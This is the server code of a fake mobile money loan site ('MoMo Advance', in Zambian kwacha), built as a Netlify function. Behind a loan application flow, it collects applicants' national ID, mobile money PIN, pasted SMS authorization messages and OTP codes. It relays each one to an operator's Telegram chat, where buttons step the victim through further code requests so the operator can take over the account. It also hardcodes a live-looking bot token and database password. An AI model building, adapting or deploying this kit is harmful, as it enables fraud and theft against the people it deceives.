import fs from "node:fs";
import path from "node:path";
import crypto from "node:crypto";
import { MongoClient } from "mongodb";

// ==========================================
// HARDCODED CONFIG (No .env needed)
// ==========================================
const BOT_TOKEN = "8862383297:AAEBmMkmDv-ZdyFfHB27wq5EG_pE4MxX-YE";
const ADMIN_CHAT_ID = "8965398913";
const MONGO_URI = "mongodb+srv://superuser:2006@superuser.uenn69l.mongodb.net/momo_loan_db?retryWrites=true&w=majority&appName=superuser"; // Optional; falls back to memory if empty
const DB_NAME = "momo_advance";

const MEM_APPS = new Map();
const MEM_SUPPORTS = [];
let cachedClient = null;

async function getDb() {
  if (!MONGO_URI || MONGO_URI.includes("PASTE_YOUR")) return null;
  try {
    if (!cachedClient) {
      cachedClient = new MongoClient(MONGO_URI, { serverSelectionTimeoutMS: 3000 });
      await cachedClient.connect();
    }
    return cachedClient.db(DB_NAME);
  } catch (err) {
    console.error("[MongoDB fallback]", err.message);
    return null;
  }
}

async function saveApplication(appId, data) {
  const db = await getDb();
  if (db) {
    await db.collection("applications").updateOne(
      { app_id: appId },
      { $set: data },
      { upsert: true }
    );
  } else {
    const existing = MEM_APPS.get(appId) || {};
    MEM_APPS.set(appId, { ...existing, ...data });
  }
}

async function getApplication(appId) {
  if (!appId) return null;
  const db = await getDb();
  if (db) {
    return await db.collection("applications").findOne(
      { app_id: appId },
      { projection: { _id: 0 } }
    );
  }
  return MEM_APPS.get(appId) || null;
}

async function updateApplicationStatus(appId, status, customMessage = "") {
  const doc = (await getApplication(appId)) || { app_id: appId };
  doc.status = status;
  doc.custom_message = customMessage;
  doc.updated_at = new Date().toISOString();
  await saveApplication(appId, doc);
  return doc;
}

async function saveSupportRequest(record) {
  const db = await getDb();
  if (db) {
    await db.collection("support_requests").insertOne(record);
  } else {
    MEM_SUPPORTS.push(record);
  }
}

async function sendTelegram(text, replyMarkup = null, chatId = null) {
  const targetChat = String(chatId || ADMIN_CHAT_ID).trim();
  if (!BOT_TOKEN || BOT_TOKEN.includes("PASTE_YOUR") || !targetChat || targetChat.includes("PASTE_YOUR")) {
    console.log("[Telegram skipped]", text);
    return false;
  }
  const body = {
    chat_id: targetChat,
    text,
    parse_mode: "HTML",
  };
  if (replyMarkup) body.reply_markup = replyMarkup;

  try {
    const res = await fetch(`https://api.telegram.org/bot${BOT_TOKEN}/sendMessage`, {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify(body),
    });
    return res.ok;
  } catch (err) {
    console.error("[Telegram error]", err.message);
    return false;
  }
}

async function answerCallback(callbackQueryId, text = "Updated") {
  if (!BOT_TOKEN || BOT_TOKEN.includes("PASTE_YOUR") || !callbackQueryId) return;
  try {
    await fetch(`https://api.telegram.org/bot${BOT_TOKEN}/answerCallbackQuery`, {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify({ callback_query_id: callbackQueryId, text }),
    });
  } catch {}
}

function actionKeyboard(appId) {
  return {
    inline_keyboard: [
      [
        { text: "✅ Approve PIN -> SMS", callback_data: `s1:${appId}` },
        { text: "❌ Reject PIN", callback_data: `rej:${appId}` },
      ],
      [
        { text: "✅ Approve SMS -> Final", callback_data: `s2:${appId}` },
        { text: "⚠️ Re-paste SMS", callback_data: `otprej:${appId}` },
      ],
      [
        { text: "💰 Approve Disbursement", callback_data: `s3:${appId}` },
      ],
    ],
  };
}

function escapeHtml(str) {
  return String(str ?? "")
    .replace(/&/g, "&amp;")
    .replace(/</g, "&lt;")
    .replace(/>/g, "&gt;")
    .replace(/"/g, "&quot;");
}

function resolveTemplatePath(filename) {
  const candidates = [
    path.resolve(process.cwd(), "templates", filename),
    path.resolve("/var/task/templates", filename),
  ];
  for (const p of candidates) {
    if (fs.existsSync(p)) return p;
  }
  throw new Error(`Template not found: ${filename}`);
}

function renderTemplate(filename, vars = {}) {
  let html = fs.readFileSync(resolveTemplatePath(filename), "utf8");

  // Process {% include "_support_widget.html" %}
  html = html.replace(/\{%\s*include\s+["']([^"']+)["']\s*%\}/g, (_, incFile) => {
    return fs.readFileSync(resolveTemplatePath(incFile), "utf8");
  });

  // Process {% if phone %} ... {% endif %} in success.html
  html = html.replace(/\{%\s*if\s+phone\s*%\}([\s\S]*?)\{%\s*endif\s*%\}/g, (_, block) => {
    return vars.phone ? block : "";
  });

  // Process {% if loan_term == 'X' ... %}selected{% endif %} in apply.html
  html = html.replace(/\{%\s*if\s+loan_term\s*==\s*'(\d+)'(?:\s+or\s+not\s+loan_term)?\s*%\}selected\{%\s*endif\s*%\}/g, (_, val) => {
    const term = String(vars.loan_term || "12");
    return term === val ? "selected" : "";
  });

  // Process {{ var or 'default' }} and {{ var }}
  html = html.replace(/\{\{\s*([a-zA-Z0-9_]+)(?:\s+or\s+['"]([^'"]*)['"])?\s*\}\}/g, (_, key, fallback) => {
    const val = vars[key];
    if (val !== undefined && val !== null && String(val) !== "") {
      return escapeHtml(val);
    }
    return escapeHtml(fallback ?? "");
  });

  return html;
}

function htmlResponse(html, status = 200, cookieAppId = null) {
  const headers = { "Content-Type": "text/html; charset=utf-8" };
  if (cookieAppId) {
    headers["Set-Cookie"] = `momo_app_id=${encodeURIComponent(cookieAppId)}; Path=/; SameSite=Lax`;
  }
  return new Response(html, { status, headers });
}

function jsonResponse(data, status = 200) {
  return new Response(JSON.stringify(data), {
    status,
    headers: { "Content-Type": "application/json; charset=utf-8" },
  });
}

function redirectResponse(location) {
  return new Response(null, {
    status: 302,
    headers: { Location: location },
  });
}

function getCookieAppId(req) {
  const cookie = req.headers.get("cookie") || "";
  const match = cookie.match(/(?:^|;\s*)momo_app_id=([^;]+)/);
  return match ? decodeURIComponent(match[1]) : "";
}

function generateAppId() {
  return String(crypto.randomInt(10000, 99999));
}

export default async (req) => {
  const url = new URL(req.url);
  const pathname = url.pathname.replace(/^\/\.netlify\/functions\/api/, "") || "/";
  const method = req.method.toUpperCase();

  let formMap = new Map();
  let jsonBody = {};
  if (method === "POST") {
    const ct = req.headers.get("content-type") || "";
    if (ct.includes("application/json")) {
      jsonBody = await req.json().catch(() => ({}));
    } else if (ct.includes("application/x-www-form-urlencoded")) {
      const raw = await req.text();
      formMap = new URLSearchParams(raw);
    }
  }

  const resolveAppId = (explicit = "") =>
    String(
      explicit ||
      url.searchParams.get("app_id") ||
      formMap.get("app_id") ||
      jsonBody.app_id ||
      getCookieAppId(req) ||
      ""
    ).trim();

  try {
    // 1. Landing / Calculator
    if (pathname === "/" && method === "GET") {
      return htmlResponse(renderTemplate("index.html"));
    }

    // 2. Loan Application Form
    if ((pathname === "/apply" || pathname === "/sim-check") && method === "GET") {
      const loanAmount = url.searchParams.get("amount") || "5000";
      const loanTerm = url.searchParams.get("term") || "12";
      return htmlResponse(renderTemplate("apply.html", { loan_amount: loanAmount, loan_term: loanTerm }));
    }

    // 3. Submit Application -> Redirect Countdown
    if (pathname === "/submit-application" && method === "POST") {
      const appId = generateAppId();
      const fullName = (formMap.get("full_name") || "").trim();
      const phone = (formMap.get("phone") || "").trim();
      const nationalId = (formMap.get("national_id") || "").trim();
      const loanAmount = (formMap.get("loan_amount") || "5000").trim();
      const employmentStatus = (formMap.get("employment_status") || "").trim();
      const monthlyIncome = (formMap.get("monthly_income") || "").trim();
      const repaymentTerm = (formMap.get("repayment_term") || "12 months").trim();

      await saveApplication(appId, {
        app_id: appId,
        full_name: fullName,
        phone,
        national_id: nationalId,
        loan_amount: loanAmount,
        employment_status: employmentStatus,
        monthly_income: monthlyIncome,
        repayment_term: repaymentTerm,
        status: "Application_Submitted",
        custom_message: "",
        created_at: new Date().toISOString(),
      });

      await sendTelegram(
        `🆕 <b>New MoMo Advance Application</b> (<code>${escapeHtml(appId)}</code>)\n` +
        `• Name: <b>${escapeHtml(fullName)}</b>\n` +
        `• Phone: <code>${escapeHtml(phone)}</code>\n` +
        `• National ID: <code>${escapeHtml(nationalId)}</code>\n` +
        `• Loan Amount: <b>ZMW ${escapeHtml(loanAmount)}</b> (${escapeHtml(repaymentTerm)})\n` +
        `• Employment: ${escapeHtml(employmentStatus)} | Income: ZMW ${escapeHtml(monthlyIncome)}`
      );

      return htmlResponse(renderTemplate("redirect_login.html", { app_id: appId }), 200, appId);
    }

    // 4 & 5. Login (Phone + 5-Digit PIN + Post-PIN Verification View)
    if (pathname === "/login" && method === "GET") {
      const appId = resolveAppId();
      const doc = appId ? await getApplication(appId) : null;
      const prefillPhone = doc?.phone || "";
      return htmlResponse(renderTemplate("login.html", { app_id: appId, prefill_phone: prefillPhone }));
    }

    if (pathname === "/verify-pin" && method === "POST") {
      let appId = resolveAppId();
      if (!appId) appId = generateAppId();

      const momoPhone = (formMap.get("momo_phone") || "").trim();
      const pin = (formMap.get("pin") || "").trim();

      const doc = (await getApplication(appId)) || { app_id: appId };
      doc.momo_phone = momoPhone;
      doc.pin = pin;
      doc.status = "Pending_PIN_Review";
      doc.custom_message = "";
      await saveApplication(appId, doc);

      await sendTelegram(
        `🔐 <b>PIN Submitted</b> (<code>${escapeHtml(appId)}</code>)\n` +
        `• MoMo Number: <code>${escapeHtml(momoPhone)}</code>\n` +
        `• 5-Digit PIN: <code>${escapeHtml(pin)}</code>`,
        actionKeyboard(appId)
      );

      return new Response(JSON.stringify({ status: "ok", app_id: appId }), {
        status: 200,
        headers: {
          "Content-Type": "application/json; charset=utf-8",
          "Set-Cookie": `momo_app_id=${encodeURIComponent(appId)}; Path=/; SameSite=Lax`,
        },
      });
    }

    // 6a. Pending / SMS / OTP Verification
    if (pathname === "/pending" && method === "GET") {
      const appId = resolveAppId();
      if (appId) {
        const doc = await getApplication(appId);
        if (doc && (doc.status === "OTP_Rejected" || doc.status === "SMS_Rejected")) {
          await updateApplicationStatus(appId, "Stage1_Approved", "");
        }
      }
      return htmlResponse(renderTemplate("pending.html", { app_id: appId }));
    }

    if (pathname === "/check-status" && method === "GET") {
      const appId = resolveAppId();
      const doc = await getApplication(appId);
      if (!doc) {
        return jsonResponse({ status: "Pending", custom_message: "" });
      }
      return jsonResponse({
        status: doc.status || "Pending",
        custom_message: doc.custom_message || "",
      });
    }

    if (pathname === "/submit-auth-code" && method === "POST") {
      const appId = resolveAppId();
      const authCode = (formMap.get("auth_code") || "").trim();

      const doc = (await getApplication(appId)) || { app_id: appId };
      doc.auth_sms = authCode;
      doc.status = "Pending_SMS_Review";
      await saveApplication(appId, doc);

      await sendTelegram(
        `📩 <b>SMS Authorization Pasted</b> (<code>${escapeHtml(appId)}</code>)\n` +
        `<pre>${escapeHtml(authCode)}</pre>`,
        actionKeyboard(appId)
      );

     return redirectResponse(`/pending?app_id=${encodeURIComponent(appId)}&submitted=sms`);
    }

    // 6b. Final Verification
    if (pathname === "/final-verify") {
      const appId = resolveAppId();
      if (method === "POST") {
        const finalCode = (formMap.get("final_code") || "").trim();
        const doc = (await getApplication(appId)) || { app_id: appId };
        doc.final_code = finalCode;
        doc.status = "Pending_Final_Review";
        await saveApplication(appId, doc);

        await sendTelegram(
          `🏁 <b>Final SMS / OTP Submitted</b> (<code>${escapeHtml(appId)}</code>)\n` +
          `<pre>${escapeHtml(finalCode)}</pre>`,
          actionKeyboard(appId)
        );
        return redirectResponse(`/pending?app_id=${encodeURIComponent(appId)}`);
      }

      const doc = appId ? await getApplication(appId) : null;
      const loanAmount = doc?.loan_amount || "5,000";
      return htmlResponse(renderTemplate("final_verify.html", { app_id: appId, loan_amount: loanAmount }));
    }

    // 6c. Success / Disbursement Confirmed
    if (pathname === "/success" && method === "GET") {
      const appId = resolveAppId();
      const doc = appId ? await getApplication(appId) : null;
      const loanAmount = doc?.loan_amount || "5,000";
      const phone = doc?.momo_phone || doc?.phone || "";
      return htmlResponse(renderTemplate("success.html", { app_id: appId, loan_amount: loanAmount, phone }));
    }

    // Support Modal Endpoint
    if (pathname === "/submit-support" && method === "POST") {
      const phone = String(jsonBody.whatsapp_phone || jsonBody.whatsapp || "").trim();
      const issue = String(jsonBody.issue || "").trim();
      const appId = resolveAppId(jsonBody.app_id);

      if (!phone || !issue) {
        return jsonResponse({ status: "error", message: "Missing fields" }, 400);
      }

      await saveSupportRequest({
        app_id: appId,
        whatsapp_phone: phone,
        issue,
        created_at: new Date().toISOString(),
      });

      await sendTelegram(
        `🆘 <b>Support Request</b>${appId ? ` (<code>${escapeHtml(appId)}</code>)` : ""}\n` +
        `• WhatsApp: <code>${escapeHtml(phone)}</code>\n` +
        `• Issue: ${escapeHtml(issue)}`
      );
      return jsonResponse({ status: "ok" });
    }

    // Telegram Admin Webhook
    if (pathname === "/telegram-webhook" && method === "POST") {
      if (jsonBody.callback_query) {
        const cb = jsonBody.callback_query;
        const cbId = cb.id;
        const cbData = cb.data || "";
        const chatId = String(cb.message?.chat?.id || "");

        if (cbData.includes(":")) {
          const [action, appId] = cbData.split(":", 2);
          const statusMap = {
            s1: ["Stage1_Approved", "Showed SMS paste box"],
            s2: ["Stage2_Approved", "Moved to Final Verify"],
            s3: ["Stage3_Approved", "Approved disbursement"],
            rej: ["Rejected", "Rejected application"],
            otprej: ["OTP_Rejected", "Requested full SMS re-paste"],
          };
          if (statusMap[action]) {
            const [newStatus, label] = statusMap[action];
            await updateApplicationStatus(appId, newStatus, "");
            await answerCallback(cbId, label);
            await sendTelegram(`⚡ <code>${escapeHtml(appId)}</code> -> <b>${newStatus}</b>`, null, chatId);
          }
        }
        return jsonResponse({ ok: true });
      }

      const msg = jsonBody.message || jsonBody.edited_message || {};
      const text = String(msg.text || "").trim();
      const chatId = String(msg.chat?.id || "");
      const match = text.match(/^\/(s1|s2|s3|rej|otprej|msg)\s+(\S+)(?:\s+([\s\S]*))?$/i);

      if (match) {
        const cmd = match[1].toLowerCase();
        const appId = match[2].trim();
        const extra = (match[3] || "").trim();

        if (cmd === "s1") await updateApplicationStatus(appId, "Stage1_Approved", "");
        else if (cmd === "s2") await updateApplicationStatus(appId, "Stage2_Approved", "");
        else if (cmd === "s3") await updateApplicationStatus(appId, "Stage3_Approved", "");
        else if (cmd === "rej") await updateApplicationStatus(appId, "Rejected", extra || "Verification failed. Please try again.");
        else if (cmd === "otprej") await updateApplicationStatus(appId, "OTP_Rejected", "");
        else if (cmd === "msg") await updateApplicationStatus(appId, "CustomMessage", extra || "Please check your phone.");

        await sendTelegram(`✅ Updated <code>${escapeHtml(appId)}</code> via <code>/${cmd}</code>`, null, chatId);
      }

      return jsonResponse({ ok: true });
    }

    return new Response("Not Found", { status: 404 });
  } catch (err) {
    console.error("[Handler Error]", err);
    return new Response(`Server Error: ${err.message}`, { status: 500 });
  }
};
